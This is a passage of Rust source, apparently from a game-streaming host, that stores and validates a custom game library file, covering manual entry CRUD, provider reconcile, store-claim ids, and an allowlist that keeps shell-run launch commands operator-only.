//! Persisted custom catalog (`library.json`): operator CRUD and provider reconcile onto [`GameEntry`].
//!
//! Lives in the hardened host config dir next to hooks.json. Manual CRUD never
//! touches provider-owned rows; provider reconcile never touches manual ones.
//! A store claim stamps `<store>:<external_id>` so GameStream app ids and client
//! art caches stay valid (design D2).
//!
//! `prep` and `command` run as the host user; other kinds name a title the host
//! resolves. Tests pin the id scheme, the v1→v2 load, and the privileged-field allowlist.
//!
//! A seat host keeps a second `library.json`, its own, in its own config folder: the same rows,
//! under `own:<12 hex>` ids the box never mints, which no other row may carry ([`Shelf`]).

use super::*;
use std::sync::{Arc, Mutex};

/// One stored row. Same shape the API returns and the console edits.
#[derive(Clone, Debug, Serialize, Deserialize, ToSchema)]
pub struct CustomEntry {
    /// Host-assigned row id; the `{id}` in the CRUD path. Not the surfaced library id.
    pub id: String,
    pub title: String,
    #[serde(default)]
    pub art: Artwork,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub launch: Option<LaunchSpec>,
    /// Each `do` runs before launch; each `undo` at session end in reverse ([`crate::hooks::run_prep`]).
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub prep: Vec<crate::hooks::PrepCmd>,
    /// Set only by provider reconcile. `None` is a manual row: reconcile never touches it, and
    /// manual CRUD refuses provider-owned rows.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub provider: Option<String>,
    /// Provider's reconcile key. Present iff `provider` is, so the host `id` can stay put.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub external_id: Option<String>,
    /// Store this row was claimed under. `None` surfaces as `custom`. Stamped on the
    /// row so id and badge stay correct while [`Catalog::claims`] is being rewritten.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub store: Option<String>,
    #[serde(default, skip_serializing_if = "GameRole::is_game")]
    pub role: GameRole,
    /// Brand token (`steam`, `heroic`) a client draws. Never bytes, never a URL. See [`GameEntry::icon`].
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub icon: Option<String>,
    /// How to find this title after a command that hands off and exits. Without it the
    /// host tracks only the child it spawned.
    #[serde(default, skip_serializing_if = "DetectHint::is_empty")]
    pub detect: DetectHint,
    /// Which workspace this title opens on ([`crate::library::OnWindow`]).
    /// Absent follows the host's display policy.
    #[serde(default, skip_serializing_if = "OnWindow::is_empty")]
    pub on_window: OnWindow,
    /// Which sessions hear this title. Absent = every session.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub audio: Option<AudioPolicy>,
    /// Catalog ids a metadata source matches on. Set only by provider reconcile.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub ids: BTreeMap<String, String>,
    /// Whether the title's files are on this host. Set only by provider reconcile.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub install: Option<super::downloads::Install>,
    /// A seat host's own title its person wrote, in their own session, or one of their plugins
    /// published. On a person's own account a title without it is neither listed nor started.
    /// Set by the host, never from a body.
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    #[schema(read_only)]
    pub person: bool,
    #[serde(flatten)]
    pub accounts: TitleAccounts,
    #[serde(flatten)]
    pub meta: GameMeta,
}

/// Audio while this title runs: which of the sessions on its display hear it.
/// `all` is the same as no policy and is stored as none.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize, ToSchema)]
pub struct AudioPolicy {
    #[serde(default)]
    pub sessions: crate::session_status::AudioSessions,
}

/// `all` means no policy: stored as none so the row and the wire stay bare.
fn audio_policy(audio: Option<AudioPolicy>) -> Option<AudioPolicy> {
    audio.filter(|a| a.sessions != crate::session_status::AudioSessions::All)
}

/// Create/replace body. No `id` — the host assigns it.
#[derive(Clone, Debug, Deserialize, ToSchema)]
pub struct CustomInput {
    pub title: String,
    #[serde(default)]
    pub art: Artwork,
    #[serde(default)]
    pub launch: Option<LaunchSpec>,
    /// Run as the host user; operator-privileged. See [`privileged_field`]. Absent on an
    /// update keeps the stored list: a writer that never read it must not clear it.
    #[serde(default)]
    pub prep: Option<Vec<crate::hooks::PrepCmd>>,
    /// A hand-added launcher tile is legal without installing the matching plugin.
    #[serde(default)]
    pub role: GameRole,
    /// Brand token. A hand-added "Steam" tile can look like one. See [`GameEntry::icon`].
    #[serde(default)]
    pub icon: Option<String>,
    /// Absent on an update keeps the stored hint, as with `prep`.
    #[serde(default)]
    pub detect: Option<DetectHint>,
    /// Absent on an update keeps the stored placement, as with `prep`.
    #[serde(default)]
    pub on_window: Option<OnWindow>,
    /// Absent on an update keeps the stored policy; `{"sessions":"all"}` clears it.
    #[serde(default)]
    pub audio: Option<AudioPolicy>,
    /// Flattened [`GameMeta`]. Replaced wholesale on update — an edit must send every field it wants kept.
    #[serde(flatten)]
    pub meta: GameMeta,
}

/// One title in a provider reconcile payload: [`CustomInput`] plus the provider's required stable key.
#[derive(Clone, Debug, Deserialize, ToSchema)]
pub struct ProviderEntryInput {
    pub external_id: String,
    pub title: String,
    #[serde(default)]
    pub art: Artwork,
    #[serde(default)]
    pub launch: Option<LaunchSpec>,
    /// Run as the host user; operator-privileged. See [`privileged_field`].
    #[serde(default)]
    pub prep: Vec<crate::hooks::PrepCmd>,
    /// Plugins emit `launchers(cfg)` tiles with `role: "launcher"`.
    #[serde(default)]
    pub role: GameRole,
    /// Brand token a plugin sets on its `launchers(cfg)` tiles. See [`GameEntry::icon`].
    #[serde(default)]
    pub icon: Option<String>,
    /// Install-dir / process hint. Needed when launch goes through the provider's own client.
    #[serde(default)]
    pub detect: DetectHint,
    /// Which workspace the title opens on; absent follows the host's display policy.
    #[serde(default)]
    pub on_window: OnWindow,
    #[serde(default)]
    pub audio: Option<AudioPolicy>,
    /// Catalog ids a metadata source matches on: `steam` → appid, `libretro` →
    /// `<system>/<No-Intro name>`. Keys `[a-z0-9_]{1,16}`, at most eight; a bad pair is dropped.
    #[serde(default)]
    pub ids: BTreeMap<String, String>,
    /// Whether the title's files are on this host, for a plugin that serves `/__install`.
    /// Absent means they are.
    #[serde(default)]
    pub install: Option<super::downloads::Install>,
    #[serde(flatten)]
    pub accounts: TitleAccounts,
    #[serde(flatten)]
    pub meta: GameMeta,
}

impl From<CustomEntry> for GameEntry {
    fn from(c: CustomEntry) -> Self {
        // Child process is the primary lifetime; `detect` is the fallback when the command
        // hands off and exits. An inferred `command` exe wins where both exist.
        let detect = c
            .launch
            .as_ref()
            .filter(|l| l.kind == "command")
            .map(|l| crate::library::spec_from_command(&l.value))
            .unwrap_or_default()
            .or_hint(&c.detect);
        let id = library_id_for(&c);
        GameEntry {
            own: is_own_id(&id),
            by_hand: false,
            id,
            store: c.store.clone().unwrap_or_else(|| "custom".into()),
            title: c.title,
            art: c.art,
            role: c.role,
            icon: c.icon,
            launch: c.launch,
            // Stays set so attribution survives the claim.
            provider: c.provider,
            detect,
            on_window: c.on_window,
            stats: None,
            first_seen_unix_ms: None,
            overrides: None,
            ids: c.ids,
            filled: BTreeMap::new(),
            install: c.install,
            accounts: c.accounts,
            meta: c.meta,
        }
    }
}

/// Where a seat host's own ids start. No store may claim `own` ([`validate_store_claim`]).
const OWN_PREFIX: &str = "own:";

/// Whether `id` is one a seat host minted for an entry of its own: `own:` and 12 lowercase hex.
pub(crate) fn is_own_id(id: &str) -> bool {
    id.strip_prefix(OWN_PREFIX).is_some_and(|hex| {
        hex.len() == 12 && hex.bytes().all(|b| matches!(b, b'0'..=b'9' | b'a'..=b'f'))
    })
}

/// Whether this host keeps entries of its own beside the box's: a seat host reading the box's
/// library. Their recipes stay in its own config folder. On a person's own account only that
/// person writes them ([`own_entries`]).
pub(crate) fn keeps_own_titles() -> bool {
    pf_paths::seat::role().is_seat_host() && pf_paths::seat::box_library_dir().is_some()
}

/// One `library.json`: the box's, or a seat host's own.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Shelf {
    Box,
    Own,
}

impl Shelf {
    /// The shelf an entry with row id `id` is on: an own id on a host that keeps them, else the
    /// box's.
    fn of(id: &str) -> Self {
        if is_own_id(id) && keeps_own_titles() {
            Shelf::Own
        } else {
            Shelf::Box
        }
    }

    /// Where an entry added on this host goes.
    fn here() -> Self {
        if keeps_own_titles() {
            Shelf::Own
        } else {
            Shelf::Box
        }
    }

    /// Hardened config dir, not CWD: `prep`/`launch` run as the host user, so the file is
    /// DACL/0600-locked like hooks.json. A seat host reads the box's from its library dir.
    fn path(self) -> PathBuf {
        match self {
            Shelf::Box => pf_paths::seat::library_dir(),
            Shelf::Own => pf_paths::config_dir(),
        }
        .join("library.json")
    }

    /// Whether `e` may sit on this shelf. An own row claims no store, so it lists under its id
    /// and never under one of the box's. A provider's own row names its title in that provider.
    fn holds(self, e: &CustomEntry) -> bool {
        match self {
            Shelf::Box => !is_own_id(&e.id),
            Shelf::Own => {
                is_own_id(&e.id)
                    && e.store.is_none()
                    && e.provider.is_some() == e.external_id.is_some()
            }
        }
    }
}

/// `library.json` v2: entries plus the store-claim map.
#[derive(Debug, Default, Serialize, Deserialize)]
pub struct Catalog {
    #[serde(default)]
    pub entries: Vec<CustomEntry>,
    /// `store id → provider id`. One provider per store; a second claimant is 409.
    /// The map, not the entries, is the claim authority, so an empty reconcile still owns
    /// the store's id space.
    #[serde(default)]
    pub claims: BTreeMap<String, String>,
    /// `provider id → the accounts its launcher knows`, as the provider last reported them.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub accounts: BTreeMap<String, Vec<LauncherAccount>>,
}

/// On-disk `library.json`: v1 is a bare array, v2 is [`Catalog`]. Untagged so v1 still loads;
/// the host always writes v2, so the first mutation migrates in place.
#[derive(Deserialize)]
#[serde(untagged)]
enum LibraryFile {
    V2(Catalog),
    Legacy(Vec<CustomEntry>),
}

/// `shelf`'s rows for a reader: a malformed file is an empty catalog. A writer loads with
/// [`read_catalog`] instead.
fn load_catalog(shelf: Shelf) -> Catalog {
    read_catalog(shelf).unwrap_or_else(|e| {
        tracing::warn!(error = %e, "library file malformed — ignoring custom entries");
        Catalog::default()
    })
}

/// `shelf`'s rows for a writer: an absent file is an empty catalog, one that does not read or
/// parse is an error, so the save that follows never replaces it. A row the shelf may not hold
/// ([`Shelf::holds`]) is left out.
fn read_catalog(shelf: Shelf) -> Result<Catalog> {
    let path = shelf.path();
    let mut catalog = match std::fs::read_to_string(&path) {
        Ok(raw) => match serde_json::from_str::<LibraryFile>(&raw) {
            Ok(LibraryFile::V2(c)) => c,
            Ok(LibraryFile::Legacy(entries)) => Catalog {
                entries,
                ..Catalog::default()
            },
            Err(e) => anyhow::bail!("parse {}: {e}", path.display()),
        },
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Catalog::default(),
        Err(e) => anyhow::bail!("read {}: {e}", path.display()),
    };
    let before = catalog.entries.len();
    catalog.entries.retain(|e| shelf.holds(e));
    if catalog.entries.len() < before {
        let left_out = before - catalog.entries.len();
        tracing::warn!(
            ?shelf,
            left_out,
            "library rows outside this file's ids left out"
        );
    }
    Ok(catalog)
}

type CatalogCache = Mutex<Option<((Option<SystemTime>, u64), Arc<Catalog>)>>;

fn catalog_cache(shelf: Shelf) -> &'static CatalogCache {
    static CACHES: [CatalogCache; 2] = [Mutex::new(None), Mutex::new(None)];
    &CACHES[shelf as usize]
}

/// The box's catalog for readers ([`catalog_of`]).
pub(crate) fn catalog() -> Arc<Catalog> {
    catalog_of(Shelf::Box)
}

/// `shelf`'s catalog for readers, parsed once and kept until its file's mtime or length moves.
/// Every list, launch and cover request reads it; parsing megabytes for each would dominate a
/// large library. Writers parse their own copy ([`read_catalog`]) and drop this one on save.
fn catalog_of(shelf: Shelf) -> Arc<Catalog> {
    let Ok(md) = std::fs::metadata(shelf.path()) else {
        return Arc::default();
    };
    let stamp = (md.modified().ok(), md.len());
    let cache = catalog_cache(shelf);
    if let Some((s, c)) = cache.lock().unwrap_or_else(|e| e.into_inner()).as_ref() {
        if *s == stamp {
            return c.clone();
        }
    }
    let parsed = Arc::new(load_catalog(shelf));
    *cache.lock().unwrap_or_else(|e| e.into_inner()) = Some((stamp, parsed.clone()));
    parsed
}

/// The box's rows.
pub fn load_custom() -> Vec<CustomEntry> {
    catalog().entries.clone()
}

/// One stored row by host id, as written — `detect` and `prep` included, which the
/// catalog read model leaves out. An own id reads this seat host's own shelf.
pub fn get_custom(id: &str) -> Option<CustomEntry> {
    catalog_of(Shelf::of(id))
        .entries
        .iter()
        .find(|e| e.id == id)
        .cloned()
}

/// The profile in view's own titles: on a seat host its own rows, on any other host the names
/// its seat published ([`own_titles`]), which start nothing there. On a person's own account a
/// row that person didn't write is left out, and on any seat one its launcher hides.
pub(crate) fn own_entries(view: &View) -> Vec<CustomEntry> {
    own_rows(view).into_iter().map(|(_, e)| e).collect()
}

/// [`own_entries`], each with its [`start_key`].
fn own_rows(view: &View) -> Vec<(Option<String>, CustomEntry)> {
    if keeps_own_titles() {
        let own = pf_paths::seat::own_account();
        let rows = catalog_of(Shelf::Own);
        return rows
            .entries
            .iter()
            .filter(|e| (e.person || !own) && e.accounts.hidden_by.is_empty())
            .map(|e| (start_key(e), e.clone()))
            .collect();
    }
    own_titles(view)
        .into_iter()
        .map(|t| (t.start.clone(), t.into()))
        .collect()
}

/// The [`start_key`]s of [`own_entries`]: what the plugins on the seat found there.
pub(crate) fn own_starts(view: &View) -> HashSet<String> {
    own_rows(view).into_iter().filter_map(|(k, _)| k).collect()
}

/// [`own_entries`] less those one of `shared`, the box's rows in `view`, lists already. The
/// box's games are in a seat's own launcher too, so a plugin there finds them again. Both rows
/// start on the seat's host, so an equal [`start_key`] starts the same game. A row with no key is
/// one no plugin found ([`GameEntry::by_hand`]).
pub(crate) fn own_beside(view: &View, shared: &[CustomEntry]) -> Vec<GameEntry> {
    let own = own_rows(view);
    let shared: HashSet<String> = match own.iter().any(|(key, _)| key.is_some()) {
        true => shared.iter().filter_map(start_key).collect(),
        false => HashSet::new(),
    };
    own.into_iter()
        .filter(|(key, _)| key.as_ref().is_none_or(|k| !shared.contains(k)))
        .map(|(key, e)| GameEntry {
            by_hand: key.is_none(),
            ..e.into()
        })
        .collect()
}

/// A hash of the plugin that published `e` and how it starts, 16 lowercase hex. `None` for a row
/// no plugin published, or one that starts nothing.
pub(crate) fn start_key(e: &CustomEntry) -> Option<String> {
    let recipe = serde_json::to_vec(&(e.provider.as_ref()?, e.launch.as_ref()?)).ok()?;
    Some(hex::encode(&Sha256::digest(recipe)[..8]))
}

/// `store id → provider id` for every claimed store ([`Catalog::claims`]).
pub fn claimed_stores() -> BTreeMap<String, String> {
    catalog().claims.clone()
}

/// Surfaced library id. Every `GameEntry` mapping and id→entry lookup goes through here.
/// Claimed: `<store>:<external_id>` (GameStream FNV-1a ids, art caches, Moonlight pins).
/// A seat host's own row: its `own:` id. Unclaimed: opaque `custom:<id>`.
pub(crate) fn library_id_for(e: &CustomEntry) -> String {
    match (e.store.as_deref(), e.external_id.as_deref()) {
        (Some(store), Some(external)) => format!("{store}:{external}"),
        _ if is_own_id(&e.id) => e.id.clone(),
        _ => format!("custom:{}", e.id),
    }
}

/// Whether `e` surfaces as `library_id`: [`library_id_for`] without building the id, for a scan
/// of the whole catalog.
pub(crate) fn has_library_id(e: &CustomEntry, library_id: &str) -> bool {
    match (e.store.as_deref(), e.external_id.as_deref()) {
        (Some(store), Some(external)) => {
            library_id
                .strip_prefix(store)
                .and_then(|rest| rest.strip_prefix(':'))
                == Some(external)
        }
        _ if is_own_id(&e.id) => e.id == library_id,
        _ => library_id.strip_prefix("custom:") == Some(e.id.as_str()),
    }
}

/// Toggle key: claimed store, else provider. `None` for a manual row — the custom store is
/// not a source and cannot be switched off. Store and provider share the string, so a
/// disabled state carries over.
pub(crate) fn source_id_for(e: &CustomEntry) -> Option<&str> {
    e.store.as_deref().or(e.provider.as_deref())
}

/// [`entry_in`] this host's own view.
pub fn entry_for_library_id(library_id: &str) -> Option<CustomEntry> {
    entry_in(&View::here(), library_id)
}

/// Gated like [`super::collect_games`]: a source switched off in `view`, or left out on a seat,
/// must not serve art (`GET /library/art` is on the paired-cert allowlist). Per-entry hide is not
/// applied here — the console draws a dimmed cover, and this resolver cannot see the caller's lane.
/// An own id is the profile in view's own title ([`own_entries`]).
fn entry_in(view: &View, library_id: &str) -> Option<CustomEntry> {
    if is_own_id(library_id) {
        return own_entries(view).into_iter().find(|e| e.id == library_id);
    }
    let gate = Gate::of(view);
    catalog()
        .entries
        .iter()
        .find(|e| has_library_id(e, library_id))
        .filter(|e| !source_off(e, &gate))
        .cloned()
}

/// The entry's art as `GET /library` lists it in `view`: its own, merged with picks and
/// metadata sources.
pub(crate) fn merged_art(view: &View, library_id: &str) -> Option<Artwork> {
    let mut g = GameEntry::from(entry_in(view, library_id)?);
    Fills::load(view).apply(&mut g);
    Some(g.art)
}

/// One [`ArtKind`] of an entry as `view` lists it: the art value [`proxy_art`] versions and
/// [`resolve_art_bytes`] reads. `None` without the row or the field. Blocking IO.
pub fn library_art_value(view: &View, library_id: &str, kind: ArtKind) -> Option<String> {
    art_field(&merged_art(view, library_id)?, kind)
}

pub(crate) fn art_field(art: &Artwork, kind: ArtKind) -> Option<String> {
    art_slot_ref(art, kind).clone()
}

fn art_slot_ref(art: &Artwork, kind: ArtKind) -> &Option<String> {
    match kind {
        ArtKind::Portrait => &art.portrait,
        ArtKind::Hero => &art.hero,
        ArtKind::Logo => &art.logo,
        ArtKind::Header => &art.header,
    }
}

pub(crate) fn art_slot(art: &mut Artwork, kind: ArtKind) -> &mut Option<String> {
    match kind {
        ArtKind::Portrait => &mut art.portrait,
        ArtKind::Hero => &mut art.hero,
        ArtKind::Logo => &mut art.logo,
        ArtKind::Header => &mut art.header,
    }
}

/// Held across load-modify-save: two providers syncing at once would each write back what
/// they loaded, and the later save would drop the earlier one's rows.
fn catalog_lock() -> std::sync::MutexGuard<'static, ()> {
    static LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());
    LOCK.lock().unwrap_or_else(|e| e.into_inner())
}

/// Every mutation path goes through here, so the first write upgrades v1. Owner-only, like
/// hooks.json: a local user must not plant `prep`/`launch`. A host that reads the box's library
/// never writes the box's file: on Windows that file is the box's live one.
fn save_catalog(shelf: Shelf, catalog: &Catalog) -> Result<()> {
    anyhow::ensure!(
        shelf == Shelf::Own || pf_paths::seat::box_library_dir().is_none(),
        "write the box's library from a host that reads it"
    );
    save_json(&shelf.path(), &serde_json::to_string_pretty(catalog)?)?;
    // Two saves inside one mtime tick can leave the same stamp on different bytes.
    *catalog_cache(shelf)
        .lock()
        .unwrap_or_else(|e| e.into_inner()) = None;
    Ok(())
}

/// A new row's id: `own:` and 12 random hex on a seat host's own shelf, else [`new_id`].
fn new_id_on(shelf: Shelf, title: &str) -> String {
    match shelf {
        Shelf::Box => new_id(title),
        Shelf::Own => format!("{OWN_PREFIX}{}", &crate::mgmt_token::random_token()[..12]),
    }
}

/// 12 hex chars from title + wall-clock nanos.
fn new_id(title: &str) -> String {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);
    hex::encode(&Sha256::digest(format!("{title}:{nanos}").as_bytes())[..6])
}

/// Distinguishes "no such entry" from the two 409 cases the mgmt layer must not map to 404.
pub enum MutateOutcome<T> {
    Done(T),
    NotFound,
    /// Belongs to this provider. Manual edits would be clobbered at the next sync.
    ProviderOwned(String),
    /// A different provider already holds this store. The second claimant is told who holds it.
    StoreClaimed {
        store: String,
        provider: String,
    },
}

/// Add a manual row: to this seat host's own shelf on a seat host ([`keeps_own_titles`]), else to
/// the box's. `person`: written in the seat's person's own session.
pub fn add_custom(input: CustomInput, person: bool) -> Result<CustomEntry> {
    let shelf = Shelf::here();
    let _serial = catalog_lock();
    let mut catalog = read_catalog(shelf)?;
    let entry = CustomEntry {
        id: new_id_on(shelf, &input.title),
        title: input.title,
        art: input.art,
        launch: input.launch,
        prep: input.prep.unwrap_or_default(),
        provider: None,
        external_id: None,
        store: None,
        role: input.role,
        icon: input.icon,
        detect: input.detect.unwrap_or_default(),
        on_window: input.on_window.unwrap_or_default(),
        audio: audio_policy(input.audio),
        ids: BTreeMap::new(),
        install: None,
        accounts: TitleAccounts::default(),
        person,
        meta: input.meta,
    };
    catalog.entries.push(entry.clone());
    save_catalog(shelf, &catalog)?;
    emit_changed("manual");
    Ok(entry)
}

/// Replace a manual row (id kept), on the shelf its id names ([`Shelf::of`]). Provider-owned rows
/// are refused — they belong to reconcile. `person` as [`add_custom`]'s: the last writer's.
pub fn update_custom(
    id: &str,
    input: CustomInput,
    person: bool,
) -> Result<MutateOutcome<CustomEntry>> {
    let shelf = Shelf::of(id);
    let _serial = catalog_lock();
    let mut catalog = read_catalog(shelf)?;
    let Some(slot) = catalog.entries.iter_mut().find(|e| e.id == id) else {
        return Ok(MutateOutcome::NotFound);
    };
    if let Some(provider) = &slot.provider {
        return Ok(MutateOutcome::ProviderOwned(provider.clone()));
    }
    slot.title = input.title;
    slot.art = input.art;
    slot.launch = input.launch;
    // Absent means keep: a writer that never read the field must not clear it.
    if let Some(prep) = input.prep {
        slot.prep = prep;
    }
    slot.role = input.role;
    slot.icon = input.icon;
    if let Some(detect) = input.detect {
        slot.detect = detect;
    }
    if let Some(on_window) = input.on_window {
        slot.on_window = on_window;
    }
    if input.audio.is_some() {
        slot.audio = audio_policy(input.audio);
    }
    slot.meta = input.meta;
    slot.person = person;
    let updated = slot.clone();
    save_catalog(shelf, &catalog)?;
    emit_changed("manual");
    Ok(MutateOutcome::Done(updated))
}

/// Delete a manual row, on the shelf its id names. Provider-owned rows are refused (see
/// [`update_custom`]).
pub fn delete_custom(id: &str) -> Result<MutateOutcome<()>> {
    let shelf = Shelf::of(id);
    let _serial = catalog_lock();
    let mut catalog = read_catalog(shelf)?;
    let Some(entry) = catalog.entries.iter().find(|e| e.id == id) else {
        return Ok(MutateOutcome::NotFound);
    };
    if let Some(provider) = &entry.provider {
        return Ok(MutateOutcome::ProviderOwned(provider.clone()));
    }
    catalog.entries.retain(|e| e.id != id);
    save_catalog(shelf, &catalog)?;
    emit_changed("manual");
    Ok(MutateOutcome::Done(()))
}

/// `prep` and `command` run through `/bin/sh -c` or `cmd.exe /c` as the host user. Returns the
/// field name for the error. Kinds on [`UNPRIVILEGED_LAUNCH_KINDS`] stay open so a plugin can
/// publish a catalogue without handing the host a program to run.
pub fn privileged_field(
    launch: Option<&LaunchSpec>,
    prep: &[crate::hooks::PrepCmd],
) -> Option<&'static str> {
    if !prep.is_empty() {
        return Some("prep");
    }
    if launch.is_some_and(|l| !UNPRIVILEGED_LAUNCH_KINDS.contains(&l.kind.as_str())) {
        return Some("launch.kind");
    }
    None
}

/// Launch kinds any lane may publish: the host builds the command from a validated value,
/// so the entry names a title rather than carrying a program. `exec` names a template in the
/// publishing plugin's manifest, which the host resolves ([`crate::library::exec`]).
/// Fail closed: a kind added to `launch.rs` and forgotten here is operator-only.
/// `gog` is listed because `launch::gog_spawn` confines the exe to a GOG install, `gamebar`
/// because the exe must be on a signed-in user's Game Bar list, `emulator` because hermir builds
/// the command for a catalog emulator; `command` is never listed (`cmd.exe /c` / `sh -c`).
const UNPRIVILEGED_LAUNCH_KINDS: &[&str] = &[
    "steam_appid",
    "steam_ui",
    "launcher_ui",
    "lutris_id",
    "heroic",
    "epic",
    "gog",
    "aumid",
    "xbox",
    "playnite",
    "uplay",
    "amazon",
    "battlenet",
    "ea",
    "rockstar",
    "exec",
    "emulator",
    "desktop_id",
    "gamebar",
];

/// Path segment / event source / console label. `manual` is reserved (the no-provider sentinel
/// in `library.changed`).
pub fn validate_provider_name(provider: &str) -> Result<(), String> {
    if provider == "manual" {
        return Err("provider id `manual` is reserved".into());
    }
    let ok = !provider.is_empty()
        && provider.len() <= 64
        && provider
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_' | '.'))
        && provider.starts_with(|c: char| c.is_ascii_lowercase() || c.is_ascii_digit());
    if ok {
        Ok(())
    } else {
        Err("provider id must be 1–64 chars of [a-z0-9._-], starting alphanumeric".into())
    }
}

/// Prefix of every claimed library id, so tighter than a provider name: no dots (ids split on
/// the first `:`; a dotted store reads as a hostname in logs). `custom` is the unclaimed
/// namespace, `own` a seat host's own; `manual` is the `library.changed` sentinel.
pub fn validate_store_claim(store: &str) -> Result<(), String> {
    if matches!(store, "custom" | "own" | "manual") {
        return Err(format!("store id `{store}` is reserved"));
    }
    let ok = !store.is_empty()
        && store.len() <= 32
        && store
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || matches!(b, b'-' | b'_'));
    if ok {
        Ok(())
    } else {
        Err("store id must be 1–32 chars of [a-z0-9_-]".into())
    }
}

/// A plugin reconciles its whole set at once, so a 400 on one tile would drop every game. Drop
/// the row, not just `launch`: a launcher tile with no launch is not shown.
pub fn sanitize_launcher_entries(inputs: &mut Vec<ProviderEntryInput>) -> Vec<(String, String)> {
    let mut dropped = Vec::new();
    inputs.retain(|e| {
        let Some(launch) = &e.launch else { return true };
        if launch.kind != "launcher_ui" || resolvable_launcher_ui(&launch.value) {
            return true;
        }
        dropped.push((e.title.clone(), launch.value.clone()));
        false
    });
    dropped
}

/// Refuse a payload whose rows would be ambiguous: an empty or duplicate `external_id`, or an
/// empty title. Any other fault belongs to one entry, so that entry is dropped and returned with
/// its reason — one odd title must not empty the provider's library.
pub fn validate_provider_payload(
    provider: &str,
    inputs: &mut Vec<ProviderEntryInput>,
) -> Result<Vec<(String, String)>, String> {
    let mut seen = std::collections::HashSet::new();
    for (i, e) in inputs.iter().enumerate() {
        if e.external_id.trim().is_empty() {
            return Err(format!("entries[{i}]: `external_id` must not be empty"));
        }
        if e.title.trim().is_empty() {
            return Err(format!("entries[{i}]: `title` must not be empty"));
        }
        if !seen.insert(e.external_id.as_str()) {
            return Err(format!(
                "entries[{i}]: duplicate `external_id` \"{}\"",
                e.external_id
            ));
        }
    }
    let exec = inputs.iter().any(|e| {
        e.launch
            .as_ref()
            .is_some_and(|l| matches!(l.kind.as_str(), "exec" | "emulator"))
    });
    let manifest = exec
        .then(|| crate::plugins::manifest::for_provider(provider))
        .flatten();
    for e in inputs.iter_mut() {
        sanitize_ids(&mut e.ids);
        sanitize_tags(&mut e.accounts);
    }
    let mut dropped = Vec::new();
    inputs.retain(|e| match entry_fault(provider, manifest.as_ref(), e) {
        None => true,
        Some(reason) => {
            dropped.push((e.external_id.clone(), reason));
            false
        }
    });
    Ok(dropped)
}

/// Why this host would never launch or detect `e`, if it would not. Closed vocabularies are
/// checked here as well as at launch, so the plugin's author sees the reason.
fn entry_fault(
    provider: &str,
    manifest: Option<&crate::plugins::manifest::PluginManifest>,
    e: &ProviderEntryInput,
) -> Option<String> {
    if let Some(launch) = &e.launch {
        let bad = |ok: bool, what: &str| {
            (!ok).then(|| format!("`launch.value` for kind `{}` {what}", launch.kind))
        };
        let fault = match launch.kind.as_str() {
            "steam_ui" => bad(
                valid_steam_ui(&launch.value),
                "must be `bigpicture` or `desktop`",
            ),
            // Vocabulary only: "not installed" is [`sanitize_launcher_entries`]'s business.
            "launcher_ui" => bad(
                known_launcher_ui(&launch.value),
                "is not a launcher this host's platform supports",
            ),
            // Interpolated into a `playnite://` URI.
            "playnite" => bad(
                valid_playnite_id(&launch.value),
                "must be a Playnite game GUID",
            ),
            // `<Identity>!<AppId>`: the host fills the publisher hash at launch.
            "xbox" => bad(valid_aumid(&launch.value), "must be `<Identity>!<AppId>`"),
            "uplay" => bad(valid_uplay_id(&launch.value), "must be a numeric game id"),
            "amazon" => bad(
                valid_amazon_id(&launch.value),
                "must be a product id (`amzn1.adg.product.…`)",
            ),
            "battlenet" => bad(
                valid_battlenet_code(&launch.value),
                "must be a launch code of [A-Za-z0-9_]",
            ),
            "ea" => bad(
                valid_ea_id(&launch.value),
                "must be a content id of [A-Za-z0-9._-]",
            ),
            "rockstar" => bad(
                valid_rockstar_title(&launch.value),
                "must be a title id of [A-Za-z0-9_]",
            ),
            "gamebar" => bad(
                valid_gamebar_exe(&launch.value),
                "must be an absolute path to an `.exe`",
            ),
            #[cfg(not(windows))]
            "desktop_id" => bad(
                crate::library::valid_desktop_id(&launch.value),
                "must be a desktop entry id",
            ),
            // A template in the publishing plugin's manifest, resolved now rather than at launch.
            "exec" => match manifest {
                None => Some(format!(
                    "`launch` for kind `exec` needs an installed plugin whose manifest declares \
                     the provider id '{provider}'"
                )),
                Some(m) => crate::library::exec_spec_is_valid(m, launch)
                    .err()
                    .map(|reason| format!("`launch` for kind `exec` is not resolvable: {reason}")),
            },
            // A catalog emulator and a file under the plugin's roots; the copy is found at launch.
            "emulator" => match manifest {
                None => Some(format!(
                    "`launch` for kind `emulator` needs an installed plugin whose manifest \
                     declares the provider id '{provider}'"
                )),
                Some(m) => crate::library::emulator_spec_is_valid(m, launch)
                    .err()
                    .map(|reason| format!("`launch` for kind `emulator` is not valid: {reason}")),
            },
            _ => None,
        };
        if fault.is_some() {
            return fault;
        }
    }
    let marker = e.detect.env_marker.as_ref()?;
    if !valid_env_key(&marker.key) {
        return Some("`detect.env_marker.key` must be 1–64 chars of [A-Za-z0-9_]".into());
    }
    marker
        .value
        .as_ref()
        .is_some_and(|v| v.len() > MAX_ENV_VALUE)
        .then(|| format!("`detect.env_marker.value` must be at most {MAX_ENV_VALUE} chars"))
}

/// [`reconcile_on`] the box's shelf.
#[cfg(test)]
fn reconcile_entries(
    entries: &mut Vec<CustomEntry>,
    provider: &str,
    store: Option<&str>,
    inputs: Vec<ProviderEntryInput>,
) -> Vec<CustomEntry> {
    reconcile_on(Shelf::Box, entries, provider, store, inputs)
}

/// Replace `provider`'s rows on `shelf` with `inputs`. Surviving titles keep their host id
